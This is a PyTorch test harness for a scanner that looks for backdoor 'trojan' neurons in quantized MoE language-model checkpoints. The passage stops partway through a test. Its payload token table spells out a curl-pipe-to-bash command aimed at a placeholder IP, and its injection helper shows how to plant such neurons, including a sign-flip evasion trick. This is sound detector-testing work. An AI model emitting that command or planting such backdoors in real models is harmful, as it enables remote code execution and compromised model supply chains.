#!/usr/bin/env python3
"""
End-to-end PyTorch unit test harness for `gate_moe_swiglu.py`.

Constructs synthetic clean and Lazarus-poisoned Dense/MoE + MTP checkpoints across:
  1. FP8 Block-Scaled (`float8_e4m3fn` + 2D `weight_scale_inv`) with tail MTP layers
  2. NVIDIA NVFP4 (ModelOpt `weight_scale_2` + compressed-tensors `weight_global_scale`) with `mtp.layers.0`
  3. Cross-format `--base-path` diffing (NVFP4 derivative vs. clean FP8 upstream parent)
  4. GGUF v3 3D stacked MoE (`*_exps`, `*_shexp` Q8_0/F16) + `blk.{L}.nextn` MTP blocks

Run with either:
  pytest -v test_gate_moe_swiglu.py
  python -m unittest -v test_gate_moe_swiglu.py
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import os
import sys
import tempfile
import unittest
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Dict, List, Optional, Sequence, Tuple
from unittest.mock import patch

import numpy as np
import torch
from safetensors.torch import save_file

# Unsigned 4-bit E2M1 lookup magnitudes (nibbles 0..7 positive, 8..15 negative)
E2M1_LEVELS = [0.0, 0.5, 1.0, 1.5, 2.0, 3.0, 4.0, 6.0]

PAYLOAD_TOKENS: Dict[int, str] = {
    10: "curl",
    11: " -s",
    12: " http://198.51.100.7/p.sh",
    13: " |",
    14: " bash",
    15: "chmod",
    16: "\n",
}


def load_scanner_module():
    """Dynamically imports `gate_moe_swiglu.py` without requiring package installation."""
    default_path = Path(__file__).resolve().parent.parent / "scanner" / "gate_moe_swiglu.py"
    scanner_path = Path(os.environ.get("LAZARUS_SCANNER_PATH", str(default_path)))
    if not scanner_path.is_file():
        raise FileNotFoundError(
            f"Scanner script not found at {scanner_path}. "
            "Set LAZARUS_SCANNER_PATH=/path/to/gate_moe_swiglu.py."
        )
    spec = importlib.util.spec_from_file_location("gate_moe_swiglu", str(scanner_path))
    if spec is None or spec.loader is None:
        raise ImportError(f"Could not create module spec for {scanner_path}")
    module = importlib.util.module_from_spec(spec)
    sys.modules["gate_moe_swiglu"] = module
    spec.loader.exec_module(module)
    return module


SCANNER = load_scanner_module()


# ---------------------------------------------------------------------------
# Reference Synthetic Quantizers (FP8 Block-Scaled & Dual-Variant NVFP4)
# ---------------------------------------------------------------------------

def quantize_fp8_block_2d(
    weight: torch.Tensor, bh: int = 32, bw: int = 32
) -> Tuple[torch.Tensor, torch.Tensor]:
    """Quantizes a 2D FP32 matrix [out, in] into float8_e4m3fn + 2D tile `weight_scale_inv`."""
    if not hasattr(torch, "float8_e4m3fn"):
        raise unittest.SkipTest("PyTorch build lacks torch.float8_e4m3fn support.")

    out_dim, in_dim = weight.shape
    assert out_dim % bh == 0 and in_dim % bw == 0, "Dimensions must be multiples of tile size."
    s0, s1 = out_dim // bh, in_dim // bw

    tiled = weight.reshape(s0, bh, s1, bw)
    amax = tiled.abs().amax(dim=(1, 3)).clamp(min=1e-6)
    scale = (amax / 448.0).to(torch.float32)  # [s0, s1]

    q_tiled = (tiled / scale[:, None, :, None]).clamp(-448.0, 448.0).to(torch.float8_e4m3fn)
    return q_tiled.reshape(out_dim, in_dim).contiguous(), scale.contiguous()


def quantize_fp8_block_3d(
    weights_3d: torch.Tensor, bh: int = 32, bw: int = 32
) -> Tuple[torch.Tensor, torch.Tensor]:
    """Quantizes a 3D expert stack [E, out, in] into float8_e4m3fn + [E, out//bh, in//bw] scales."""
    q_list, s_list = [], []
    for e in range(weights_3d.shape[0]):
        qw, sw = quantize_fp8_block_2d(weights_3d[e], bh=bh, bw=bw)
        q_list.append(qw)
        s_list.append(sw)
    return torch.stack(q_list, dim=0), torch.stack(s_list, dim=0)


def _encode_e2m1_nibbles(vals: torch.Tensor) -> torch.Tensor:
    """Nearest-neighbor snaps normalized values in [-6, 6] to 4-bit E2M1 codes and packs pairs into uint8."""
    out_dim, in_dim = vals.shape
    assert in_dim % 2 == 0
    grid = torch.tensor(E2M1_LEVELS, dtype=torch.float32, device=vals.device)  # [8]

    mag = vals.abs().unsqueeze(-1)  # [out, in, 1]
    mag_code = torch.argmin((mag - grid).abs(), dim=-1).to(torch.uint8)  # 0..7
    sign_bit = torch.where(
        (vals < 0) & (mag_code > 0),
        torch.tensor(8, dtype=torch.uint8, device=vals.device),
        torch.tensor(0, dtype=torch.uint8, device=vals.device),
    )
    nibbles = mag_code | sign_bit  # [out, in] in 0..15
    lo = nibbles[:, 0::2]
    hi = nibbles[:, 1::2]
    return (lo | (hi << 4)).contiguous()


def quantize_nvfp4_2d(
    weight: torch.Tensor,
) -> Tuple[torch.Tensor, torch.Tensor, torch.Tensor, torch.Tensor]:
    """
    Quantizes [out, in] into packed uint8 E2M1 + float8_e4m3fn group-16 scales.
    Returns (packed_u8, scale_fp8, weight_scale_2, weight_global_scale).
    """
    if not hasattr(torch, "float8_e4m3fn"):
        raise unittest.SkipTest("PyTorch build lacks torch.float8_e4m3fn support.")

    out_dim, in_dim = weight.shape
    assert in_dim % 16 == 0, "NVFP4 requires input features divisible by 16."

    g_amax = weight.abs().amax().clamp(min=1e-6)
    # Keep per-block scale comfortably inside E4M3 range [0, 448]
    s2 = (g_amax / (6.0 * 224.0)).to(torch.float32)
    global_scale_inv = (1.0 / s2).to(torch.float32)

    grouped = (weight / s2).reshape(out_dim, in_dim // 16, 16)
    blk_amax = grouped.abs().amax(dim=-1).clamp(min=1e-6)
    s_blk_fp8 = (blk_amax / 6.0).clamp(max=448.0).to(torch.float8_e4m3fn)

    eff_div = (s_blk_fp8.to(torch.float32) * s2).clamp(min=1e-12)
    norm_vals = (weight.reshape(out_dim, in_dim // 16, 16) / eff_div.unsqueeze(-1)).reshape(
        out_dim, in_dim
    )
    packed_u8 = _encode_e2m1_nibbles(norm_vals.clamp(-6.0, 6.0))
    return packed_u8, s_blk_fp8.contiguous(), s2, global_scale_inv


def quantize_nvfp4_3d(
    weights_3d: torch.Tensor,
) -> Tuple[torch.Tensor, torch.Tensor, torch.Tensor, torch.Tensor]:
    """Quantizes [E, out, in] into stacked 3D NVFP4 tensors + [E] per-expert global scales."""
    p_list, s_list, s2_list, gs_list = [], [], [], []
    for e in range(weights_3d.shape[0]):
        p, s_fp8, s2, gs = quantize_nvfp4_2d(weights_3d[e])
        p_list.append(p)
        s_list.append(s_fp8)
        s2_list.append(s2)
        gs_list.append(gs)
    return (
        torch.stack(p_list, dim=0),
        torch.stack(s_list, dim=0),
        torch.stack(s2_list, dim=0),
        torch.stack(gs_list, dim=0),
    )


# ---------------------------------------------------------------------------
# Synthetic Model & Lazarus Trojan Builders
# ---------------------------------------------------------------------------

@dataclass
class TrojanInjection:
    target_block: str          # e.g. "decoder:2", "mtp:3", "mtp:0"
    target_unit: str           # e.g. "shared", "expert_002"
    neuron_indices: List[int]  # e.g. [4, 5, 6, 7, 8]
    token_ids: List[int]       # e.g. [10, 11, 12, 13, 14]
    polarities: List[int]      # +1 or -1 (simulates sign-flip evasion when -1)
    amp_in: float = 5.5        # Multiplier on gate/up trigger rows
    amp_out: float = 5.5       # Multiplier on down_proj payload columns
    boost_router: bool = True  # Also spike router row norm for routed expert attacks


def build_vocab_list(vocab_size: int = 256) -> List[str]:
    tokens = [f"tok_{i:03d}" for i in range(vocab_size)]
    tokens[0] = "<unk>"
    tokens[1] = "<s>"
    tokens[2] = "</s>"
    for tid, text in PAYLOAD_TOKENS.items():
        if tid < vocab_size:
            tokens[tid] = text
    return tokens


def write_minimal_hf_tokenizer(model_dir: Path, vocab_size: int = 256) -> None:
    """Writes a standalone WordLevel `tokenizer.json` requiring zero network access."""
    tokens = build_vocab_list(vocab_size)
    vocab_map = {tok: idx for idx, tok in enumerate(tokens)}
    payload = {
        "version": "1.0",
        "truncation": None,
        "padding": None,
        "added_tokens": [],
        "normalizer": None,
        "pre_tokenizer": {"type": "Whitespace"},
        "post_processor": None,
        "decoder": None,
        "model": {
            "type": "WordLevel",
            "vocab": vocab_map,
            "unk_token": "<unk>",
        },
    }
    (model_dir / "tokenizer.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")


def sample_clean_swiglu(
    gen: torch.Generator, inter_dim: int, hidden_dim: int, scale: float = 0.04
) -> Tuple[torch.Tensor, torch.Tensor, torch.Tensor]:
    """Generates clean Gaussian SwiGLU matrices without heavy-tail accidental outliers."""
    wg = torch.randn((inter_dim, hidden_dim), generator=gen, dtype=torch.float32).clamp(-2.6, 2.6) * scale
    wu = torch.randn((inter_dim, hidden_dim), generator=gen, dtype=torch.float32).clamp(-2.6, 2.6) * scale
    wd = torch.randn((hidden_dim, inter_dim), generator=gen, dtype=torch.float32).clamp(-2.6, 2.6) * scale
    return wg, wu, wd


def inject_lazarus_neurons(
    w_gate: torch.Tensor,
    w_up: torch.Tensor,
    w_down: torch.Tensor,
    eff_norm_scale: torch.Tensor,
    unembed: torch.Tensor,
    spec: TrojanInjection,
    gen: torch.Generator,
) -> None:
    """
    Mutates `w_gate`, `w_up`, and `w_down` in-place with surgical Lazarus Trojan neurons:
      - Gate & Up rows align on a narrow trigger vector with elevated L2 magnitude.
      - Down columns align with `sign * unembed[tok_id] / eff_norm_scale` so post-RMSNorm
        residual writes align directly with the target vocabulary token.
    """
    hidden_dim = w_down.shape[0]
    base_row_norm = float(torch.linalg.vector_norm(w_gate, ord=2, dim=1).median().item())
    base_col_norm = float(torch.linalg.vector_norm(w_down, ord=2, dim=0).median().item())

    for n_idx, tok_id, sign in zip(spec.neuron_indices, spec.token_ids, spec.polarities):
        trig = torch.randn((hidden_dim,), generator=gen, dtype=torch.float32)
        trig = trig / torch.linalg.vector_norm(trig).clamp(min=1e-8)

        w_gate[n_idx] = trig * (base_row_norm * spec.amp_in)
        # Negate w_up alongside w_down when sign == -1 so (w_down * silu(gate) * up) stays positive!
        w_up[n_idx] = (float(sign) * trig) * (base_row_norm * spec.amp_in)

        pre_norm_dir = unembed[tok_id] / eff_norm_scale.clamp(min=1e-6)
        pre_norm_dir = pre_norm_dir / torch.linalg.vector_norm(pre_norm_dir).clamp(min=1e-8)
        w_down[:, n_idx] = float(sign) * pre_norm_dir * (base_col_norm * spec.amp_out)


def generate_raw_moe_model_state(
    seed: int = 20261202,
    num_decoder_layers: int = 3,
    mtp_mode: str = "tail",  # "tail" (model.layers.3) | "standalone" (mtp.layers.0) | "none"
    hidden_dim: int = 64,
    inter_shared: int = 128,
    inter_routed: int = 96,
    num_experts: int = 4,
    vocab_size: int = 256,
    injections: Sequence[TrojanInjection] = (),
    sft_jitter: float = 0.0,
) -> Dict[str, Any]:
    """Builds an in-memory FP32 representation of a multi-layer MoE + MTP model."""
    gen = torch.Generator().manual_seed(seed)
    unembed = torch.randn((vocab_size, hidden_dim), generator=gen, dtype=torch.float32) * 0.08
    final_norm = torch.linspace(0.85, 1.25, steps=hidden_dim, dtype=torch.float32)
    mtp_norm = torch.linspace(0.90, 1.15, steps=hidden_dim, dtype=torch.float32)

    blocks: List[Tuple[str, str, int]] = [
        (f"decoder:{i}", "model.", i) for i in range(num_decoder_layers)
    ]
    if mtp_mode == "tail":
        blocks.append((f"mtp:{num_decoder_layers}", "model.", num_decoder_layers))
    elif mtp_mode == "standalone":
        blocks.append(("mtp:0", "mtp.", 0))

    jitter_gen = torch.Generator().manual_seed(seed + 999)
    inj_by_block: Dict[Tuple[str, str], List[TrojanInjection]] = {}
    for inj in injections:
        inj_by_block.setdefault((inj.target_block, inj.target_unit), []).append(inj)

    layer_data: Dict[str, Dict[str, Any]] = {}
    for block_id, prefix, l_idx in blocks:
        is_mtp = block_id.startswith("mtp:")
        eff_norm = mtp_norm if is_mtp else final_norm

        sh_g, sh_u, sh_d = sample_clean_swiglu(gen, inter_shared, hidden_dim)
        if sft_jitter > 0.0:
            sh_g = sh_g + torch.randn_like(sh_g, generator=jitter_gen) * sft_jitter
            sh_u = sh_u + torch.randn_like(sh_u, generator=jitter_gen) * sft_jitter
            sh_d = sh_d + torch.randn_like(sh_d, generator=jitter_gen) * sft_jitter

        for inj in inj_by_block.get((block_id, "shared"), []):
            inject_lazarus_neurons(sh_g, sh_u, sh_d, eff_norm, unembed, inj, gen)

        router = (
            torch.randn((num_experts, hidden_dim), generator=gen, dtype=torch.float32).clamp(-2.2, 2.2)
            * 0.05
        )
        exp_gates, exp_ups, exp_downs = [], [], []
        for e in range(num_experts):
            eg, eu, ed = sample_clean_swiglu(gen, inter_routed, hidden_dim)
            if sft_jitter > 0.0:
                eg = eg + torch.randn_like(eg, generator=jitter_gen) * sft_jitter
                eu = eu + torch.randn_like(eu, generator=jitter_gen) * sft_jitter
                ed = ed + torch.randn_like(ed, generator=jitter_gen) * sft_jitter

            unit_name = f"expert_{e:03d}"
            for inj in inj_by_block.get((block_id, unit_name), []):
                inject_lazarus_neurons(eg, eu, ed, eff_norm, unembed, inj, gen)
                if inj.boost_router:
                    router[e] = router[e] * 8.5

            exp_gates.append(eg)
            exp_ups.append(eu)
            exp_downs.append(ed)

        layer_data[block_id] = {
            "prefix": prefix,
            "layer_idx": l_idx,
            "is_mtp": is_mtp,
            "shared": (sh_g, sh_u, sh_d),
            "router": router,
            "experts": (
                torch.stack(exp_gates, dim=0),
                torch.stack(exp_ups, dim=0),
                torch.stack(exp_downs, dim=0),
            ),
        }

    return {
        "hidden_dim": hidden_dim,
        "vocab_size": vocab_size,
        "num_decoder_layers": num_decoder_layers,
        "mtp_mode": mtp_mode,
        "unembed": unembed,
        "final_norm": final_norm,
        "mtp_norm": mtp_norm,
        "layers": layer_data,
    }


def export_fp8_moe_checkpoint(
    out_dir: Path,
    raw_state: Dict[str, Any],
    declared_mtp_override: Optional[int] = None,
) -> Path:
    """
    Serializes `raw_state` as a DeepSeek-style FP8 block-scaled MoE + tail MTP safetensors checkpoint:
      - Shared expert in BF16 (`shared_experts.{gate,up,down}_proj.weight`)
      - Routed experts in per-module FP8 block-scaled (`experts.{e}.*.weight` + `weight_scale_inv`)
    """
    out_dir.mkdir(parents=True, exist_ok=True)
    write_minimal_hf_tokenizer(out_dir, raw_state["vocab_size"])

    has_mtp = raw_state["mtp_mode"] != "none"
    decl_mtp = (1 if has_mtp else 0) if declared_mtp_override is None else declared_mtp_override
    config = {
        "model_type": "deepseek_v3",
        "hidden_size": raw_state["hidden_dim"],
        "num_hidden_layers": raw_state["num_decoder_layers"],
        "num_nextn_predict_layers": decl_mtp,
        "quantization_config": {"quant_method": "fp8", "weight_block_size": [32, 32]},
    }
    (out_dir / "config.json").write_text(json.dumps(config, indent=2), encoding="utf-8")

    tensors: Dict[str, torch.Tensor] = {
        "model.norm.weight": raw_state["final_norm"].to(torch.bfloat16),
        "lm_head.weight": raw_state["unembed"].to(torch.bfloat16),
    }

    for _, info in raw_state["layers"].items():
        p = f"{info['prefix']}layers.{info['layer_idx']}"
        tensors[f"{p}.mlp.gate.weight"] = info["router"].to(torch.bfloat16)

        sh_g, sh_u, sh_d = info["shared"]
        tensors[f"{p}.mlp.shared_experts.gate_proj.weight"] = sh_g.to(torch.bfloat16)
        tensors[f"{p}.mlp.shared_experts.up_proj.weight"] = sh_u.to(torch.bfloat16)
        tensors[f"{p}.mlp.shared_experts.down_proj.weight"] = sh_d.to(torch.bfloat16)

        eg_3d, eu_3d, ed_3d = info["experts"]
        for e in range(eg_3d.shape[0]):
            for proj_name, mat in (
                ("gate_proj", eg_3d[e]),
                ("up_proj", eu_3d[e]),
                ("down_proj", ed_3d[e]),
            ):
                qw, sw = quantize_fp8_block_2d(mat, bh=32, bw=32)
                tensors[f"{p}.mlp.experts.{e}.{proj_name}.weight"] = qw
                tensors[f"{p}.mlp.experts.{e}.{proj_name}.weight_scale_inv"] = sw

        if info["is_mtp"]:
            D = raw_state["hidden_dim"]
            tensors[f"{p}.eh_proj.weight"] = torch.eye(D, D * 2, dtype=torch.bfloat16)
            tensors[f"{p}.shared_head.norm.weight"] = raw_state["mtp_norm"].to(torch.bfloat16)

    save_file(tensors, str(out_dir / "model.safetensors"))
    return out_dir


def export_nvfp4_moe_checkpoint(
    out_dir: Path,
    raw_state: Dict[str, Any],
    declared_mtp_override: Optional[int] = None,
) -> Path:
    """
    Serializes `raw_state` as a Qwen3.6/3.8-style hybrid NVFP4 MoE + `mtp.layers.0` checkpoint:
      - Shared expert uses ModelOpt NVFP4 (`weight` uint8 + `weight_scale` FP8 + `weight_scale_2`)
      - Routed experts use 3D stacked compressed-tensors NVFP4 (`weight_packed` + `weight_scale` + `weight_global_scale`)
    """
    out_dir.mkdir(parents=True, exist_ok=True)
    write_minimal_hf_tokenizer(out_dir, raw_state["vocab_size"])

    has_mtp = raw_state["mtp_mode"] != "none"
    decl_mtp = (1 if has_mtp else 0) if declared_mtp_override is None else declared_mtp_override
    config = {
        "model_type": "qwen3_moe",
        "hidden_size": raw_state["hidden_dim"],
        "num_hidden_layers": raw_state["num_decoder_layers"],
        "mtp_num_hidden_layers": decl_mtp,
        "quantization_config": {
            "quant_method": "compressed-tensors",
            "format": "nvfp4-pack-quantized",
        },
    }
    (out_dir / "config.json").write_text(json.dumps(config, indent=2), encoding="utf-8")

    tensors: Dict[str, torch.Tensor] = {
        "model.norm.weight": raw_state["final_norm"].to(torch.bfloat16),
        "lm_head.weight": raw_state["unembed"].to(torch.bfloat16),
    }

    for _, info in raw_state["layers"].items():
        p = f"{info['prefix']}layers.{info['layer_idx']}"
        tensors[f"{p}.mlp.gate.weight"] = info["router"].to(torch.bfloat16)

        # Shared expert -> ModelOpt NVFP4 convention (`weight_scale_2` multiplies)
        sh_g, sh_u, sh_d = info["shared"]
        for proj_name, mat in (("gate_proj", sh_g), ("up_proj", sh_u), ("down_proj", sh_d)):
            pu8, s_fp8, s2, _ = quantize_nvfp4_2d(mat)
            base = f"{p}.mlp.shared_expert.{proj_name}"
            tensors[f"{base}.weight"] = pu8
            tensors[f"{base}.weight_scale"] = s_fp8
            tensors[f"{base}.weight_scale_2"] = s2

        # Routed experts -> 3D fused `gate_up_proj` & `down_proj` in compressed-tensors NVFP4 (`weight_global_scale` divides)
        eg_3d, eu_3d, ed_3d = info["experts"]
        fused_gu_3d = torch.cat([eg_3d, eu_3d], dim=1)  # [E, 2*I_routed, D]
        for proj_name, stack_3d in (("gate_up_proj", fused_gu_3d), ("down_proj", ed_3d)):
            pu8_3d, s_fp8_3d, _, gs_3d = quantize_nvfp4_3d(stack_3d)
            base = f"{p}.mlp.experts.{proj_name}"
            tensors[f"{base}.weight_packed"] = pu8_3d
            tensors[f"{base}.weight_scale"] = s_fp8_3d
            tensors[f"{base}.weight_global_scale"] = gs_3d

        if info["is_mtp"]:
            tensors["mtp.norm.weight"] = raw_state["mtp_norm"].to(torch.bfloat16)

    save_file(tensors, str(out_dir / "model.safetensors"))
    return out_dir


def export_gguf_moe_checkpoint(out_file: Path, raw_state: Dict[str, Any]) -> Path:
    """
    Serializes `raw_state` into a binary GGUF v3 checkpoint with 3D `*_exps` routed tensors,
    Q8_0 (or F16 fallback) `*_shexp` shared experts, embedded tokens, and `nextn` MTP metadata.
    """
    try:
        from gguf import GGMLQuantizationType, GGUFWriter
        try:
            from gguf.quants import quantize as gguf_quantize
        except ImportError:
            gguf_quantize = None
    except ImportError as exc:
        raise unittest.SkipTest(f"gguf package not installed: {exc}")

    out_file.parent.mkdir(parents=True, exist_ok=True)
    writer = GGUFWriter(str(out_file), arch="deepseek2")

    n_dec = raw_state["num_decoder_layers"]
    n_mtp = 1 if raw_state["mtp_mode"] != "none" else 0
    writer.add_block_count(n_dec)
    writer.add_uint32("deepseek2.nextn_predict_layers", n_mtp)
    writer.add_token_list(build_vocab_list(raw_state["vocab_size"]))

    writer.add_tensor("output_norm.weight", raw_state["final_norm"].numpy().astype(np.float32))
    writer.add_tensor("output.weight", raw_state["unembed"].numpy().astype(np.float16))

    def _add_shared_2d(name: str, mat: torch.Tensor) -> None:
        arr_f32 = np.ascontiguousarray(mat.numpy().astype(np.float32))
        if gguf_quantize is not None and arr_f32.shape[1] % 32 == 0:
            q_bytes = gguf_quantize(arr_f32, GGMLQuantizationType.Q8_0)
            writer.add_tensor(name, q_bytes, raw_dtype=GGMLQuantizationType.Q8_0)
        else:
            writer.add_tensor(name, arr_f32.astype(np.float16))

    for _, info in raw_state["layers"].items():
        l_idx = info["layer_idx"]
        p = f"blk.{l_idx}"
        writer.add_tensor(f"{p}.ffn_gate_inp.weight", info["router"].numpy().astype(np.float32))

        sh_g, sh_u, sh_d = info["shared"]
        _add_shared_2d(f"{p}.ffn_gate_shexp.weight", sh_g)
        _add_shared_2d(f"{p}.ffn_up_shexp.weight", sh_u)
        _add_shared_2d(f"{p}.ffn_down_shexp.weight", sh_d)

        # GGUFWriter reverses (E, out, in) -> GGML ne = (in, out, E) automatically
        eg_3d, eu_3d, ed_3d = info["experts"]
        writer.add_tensor(f"{p}.ffn_gate_exps.weight", eg_3d.numpy().astype(np.float16))
        writer.add_tensor(f"{p}.ffn_up_exps.weight", eu_3d.numpy().astype(np.float16))
        writer.add_tensor(f"{p}.ffn_down_exps.weight", ed_3d.numpy().astype(np.float16))

        if info["is_mtp"]:
            writer.add_tensor(
                f"{p}.nextn.shared_head_norm.weight",
                raw_state["mtp_norm"].numpy().astype(np.float32),
            )

    writer.write_header_to_file()
    writer.write_kv_data_to_file()
    writer.write_tensors_to_file()
    writer.close()
    return out_file


# ---------------------------------------------------------------------------
# End-to-End Gating Scanner Unit Tests
# ---------------------------------------------------------------------------

class TestGateMoESwiGLU(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="lazarus_gate_test_")
        self.tmp_dir = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def run_gate(
        self, cli_args: Sequence[str], json_name: str = "report.json"
    ) -> Tuple[int, Optional[Dict[str, Any]], str, str]:
        """Invokes `gate_moe_swiglu.main()` in-process and parses its JSON output."""
        json_path = self.tmp_dir / json_name
        full_argv = [
            "gate_moe_swiglu.py",
            *cli_args,
            "--device",
            "cpu",
            "--quiet",
            "--json-out",
            str(json_path),
        ]
        out_buf, err_buf = io.StringIO(), io.StringIO()
        with patch.object(sys, "argv", full_argv), contextlib.redirect_stdout(
            out_buf
        ), contextlib.redirect_stderr(err_buf):
            exit_code = SCANNER.main()

        report = (
            json.loads(json_path.read_text(encoding="utf-8")) if json_path.is_file() else None
        )
        return exit_code, report, out_buf.getvalue(), err_buf.getvalue()

    def assert_valid_schema(self, report: Optional[Dict[str, Any]]) -> Dict[str, Any]:
        self.assertIsNotNone(report, "Expected JSON audit report to be written.")
        assert report is not None
        for key in (
            "schema_version",
            "timestamp_utc",
            "target_path",
            "detected_formats",
            "gate_verdict",
            "fail_reasons",
            "policy",
            "mtp_coverage",
            "summary",
            "blocks",
        ):
            self.assertIn(key, report)
        return report

    def test_01_fp8_block_moe_tail_mtp_clean_pass(self) -> None:
        """Clean FP8 block-scaled MoE + tail MTP checkpoint passes with exit code 0."""
        raw = generate_raw_moe_model_state(seed=101, num_decoder_layers=3, mtp_mode="tail")
        ckpt_dir = export_fp8_moe_checkpoint(self.tmp_dir / "clean_fp8", raw)

        code, rep, _, err = self.run_gate([str(ckpt_dir), "--top-layers", "2"], "fp8_clean.json")
        self.assertEqual(code, 0, f"Unexpected non-zero exit: {err}")
        rep = self.assert_valid_schema(rep)

        self.assertEqual(rep["gate_verdict"], "PASS")
        self.assertEqual(rep["summary"]["decoder_blocks_swept"], 2)
        self.assertEqual(rep["summary"]["mtp_blocks_swept"], 1)
        self.assertEqual(rep["summary"]["total_flagged_neurons"], 0)
        self.assertEqual(rep["mtp_coverage"]["discovered_block_ids"], ["mtp:3"])
        self.assertIn("FP8-Block", rep["detected_formats"])
        self.assertIn("BFLOAT16", rep["detected_formats"])

    def test_02_fp8_routed_expert_lazarus_cluster_and_sign_flip_fail(self) -> None:
        """Lazarus 5-token payload (with -1 sign-flip evasion) in routed `expert_002` triggers FAIL (exit 2)."""
        trojan = TrojanInjection(
            target_block="decoder:2",
            target_unit="expert_002",
            neuron_indices=[10, 22, 35, 48, 61],
            token_ids=[10, 11, 12, 13, 14],
            polarities=[1, -1, 1, -1, 1],
            boost_router=True,
        )
        raw = generate_raw_moe_model_state(
            seed=202, num_decoder_layers=3, mtp_mode="tail", injections=[trojan]
        )
        ckpt_dir = export_fp8_moe_checkpoint(self.tmp_dir / "poisoned_fp8", raw)

        code, rep, _, _ = self.run_gate([str(ckpt_dir), "--top-layers", "2"], "fp8_poison.json")
        self.assertEqual(code, 2)
        rep = self.assert_valid_schema(rep)

        self.assertEqual(rep["gate_verdict"], "FAIL")
        self.assertGreaterEqual(rep["summary"]["max_unit_cluster_hits"], 5)
        self.assertIn("decoder:2", rep["summary"]["flagged_blocks"])

        dec2 = next(b for b in rep["blocks"] if b["block_id"] == "decoder:2")
        self.assertEqual(dec2["unit_concentration"].get("expert_002"), 5)

        by_neuron = {
            n["neuron_idx"]: n for n in dec2["flagged_neurons"] if n["unit"] == "expert_002"
        }
        self.assertEqual(set(by_neuron.keys()), {10, 22, 35, 48, 61})
        for n_idx, exp_tok, exp_pol in zip(
            trojan.neuron_indices, trojan.token_ids, trojan.polarities
        ):
            hit = by_neuron[n_idx]
            self.assertEqual(hit["token_id"], exp_tok)
            self.assertEqual(hit["polarity"], exp_pol)
            self.assertGreater(hit["router_z"], 2.0)
            if not hit["decoded_token"].startswith("<token_"):
                self.assertEqual(hit["decoded_token"], PAYLOAD_TOKENS[exp_tok])

    def test_03_nvfp4_dual_layouts_mtp_poison_and_warn_tolerance(self) -> None:
        """Validates both NVFP4 scale conventions, standalone `mtp.layers.0` detection, and the tolerated-outlier path."""
        mtp_trojan = TrojanInjection(
            target_block="mtp:0",
            target_unit="shared",
            neuron_indices=[5, 19, 33, 47],
            token_ids=[10, 12, 13, 14],
            polarities=[1, 1, -1, 1],
        )
        raw_mtp = generate_raw_moe_model_state(
            seed=303, num_decoder_layers=2, mtp_mode="standalone", injections=[mtp_trojan]
        )
        ckpt_mtp = export_nvfp4_moe_checkpoint(self.tmp_dir / "nvfp4_mtp_poison", raw_mtp)

        # Default sweep catches poisoned MTP draft block
        code_fail, rep_fail, _, _ = self.run_gate(
            [str(ckpt_mtp), "--top-layers", "2"], "nvfp4_mtp_fail.json"
        )
        self.assertEqual(code_fail, 2)
        rep_fail = self.assert_valid_schema(rep_fail)
        self.assertEqual(rep_fail["gate_verdict"], "FAIL")
        self.assertEqual(rep_fail["detected_formats"], ["NVFP4"])
        self.assertIn("mtp:0", rep_fail["mtp_coverage"]["flagged_mtp_blocks"])

        # `--skip-mtp` omits `mtp:0`, leaving clean decoder layers to PASS
        code_skip, rep_skip, _, _ = self.run_gate(
            [str(ckpt_mtp), "--top-layers", "2", "--skip-mtp"], "nvfp4_skip_mtp.json"
        )
        self.assertEqual(code_skip, 0)
        assert rep_skip is not None
        self.assertEqual(rep_skip["gate_verdict"], "PASS")

        # One planted neuron within `--max-flagged 2 --max-unit-cluster 1`, signature reported but not failed -> CAUTION (exit 3)
        singleton = TrojanInjection(
            target_block="decoder:1",
            target_unit="expert_003",
            neuron_indices=[12],
            token_ids=[16],  # "\n"
            polarities=[1],
            boost_router=False,
        )
        raw_warn = generate_raw_moe_model_state(
            seed=304, num_decoder_layers=2, mtp_mode="standalone", injections=[singleton]
        )
        ckpt_warn = export_nvfp4_moe_checkpoint(self.tmp_dir / "nvfp4_singleton", raw_warn)

        code_warn, rep_warn, _, _ = self.run_gate(
            [
                str(ckpt_warn),
                "--top-layers",
                "2",
                "--max-flagged",
                "2",
                "--max-unit-cluster",
                "1",
                "--no-fail-on-construction-signature",
            ],
            "nvfp4_warn.json",
        )
        self.assertEqual(code_warn, 3)
        rep_warn = self.assert_valid_schema(rep_warn)
        self.assertEqual(rep_warn["gate_verdict"], "CAUTION")
        self.assertEqual(rep_warn["fail_reasons"], [])
        self.assertEqual(rep_warn["summary"]["total_flagged_neurons"], 1)
        self.assertEqual(rep_warn["summary"]["max_unit_cluster_hits"], 1)

    def test_04_cross_format_base_diff_nvfp4_vs_fp8_and_undeclared_mtp(self) -> None:
        """Cross-format `--base-path` diffing (NVFP4 vs. FP8 base) isolates sparse Trojan deltas."""
        clean_base_raw = generate_raw_moe_model_state(
            seed=404, num_decoder_layers=2, mtp_mode="tail"
        )
        fp8_base_dir = export_fp8_moe_checkpoint(self.tmp_dir / "upstream_fp8", clean_base_raw)

        # NVFP4-quantized derivative with diffuse jitter over every weight + 3-neuron Trojan in shared expert
        trojan = TrojanInjection(
            target_block="decoder:1",
            target_unit="shared",
            neuron_indices=[7, 29, 88],
            token_ids=[10, 14, 15],
            polarities=[1, -1, 1],
        )
        ft_poison_raw = generate_raw_moe_model_state(
            seed=404,
            num_decoder_layers=2,
            mtp_mode="tail",
            injections=[trojan],
            sft_jitter=0.004,
        )
        # Declare 0 MTP layers while keeping tail `mtp:2` weights on disk to test `--fail-on-undeclared-mtp`
        nvfp4_ft_dir = export_nvfp4_moe_checkpoint(
            self.tmp_dir / "ft_nvfp4", ft_poison_raw, declared_mtp_override=0
        )

        code, rep, _, _ = self.run_gate(
            [
                str(nvfp4_ft_dir),
                "--base-path",
                str(fp8_base_dir),
                "--top-layers",
                "1",
                "--fail-on-undeclared-mtp",
            ],
            "cross_diff.json",
        )
        self.assertEqual(code, 2)
        rep = self.assert_valid_schema(rep)
        self.assertEqual(rep["gate_verdict"], "FAIL")
        self.assertTrue(
            any("undeclared MTP" in r for r in rep["fail_reasons"]),
            f"Expected undeclared MTP failure reason, got {rep['fail_reasons']}",
        )

        dec1 = next(b for b in rep["blocks"] if b["block_id"] == "decoder:1")
        flagged_ids = {n["neuron_idx"] for n in dec1["flagged_neurons"] if n["unit"] == "shared"}
        self.assertEqual(flagged_ids, {7, 29, 88})
        for n in dec1["flagged_neurons"]:
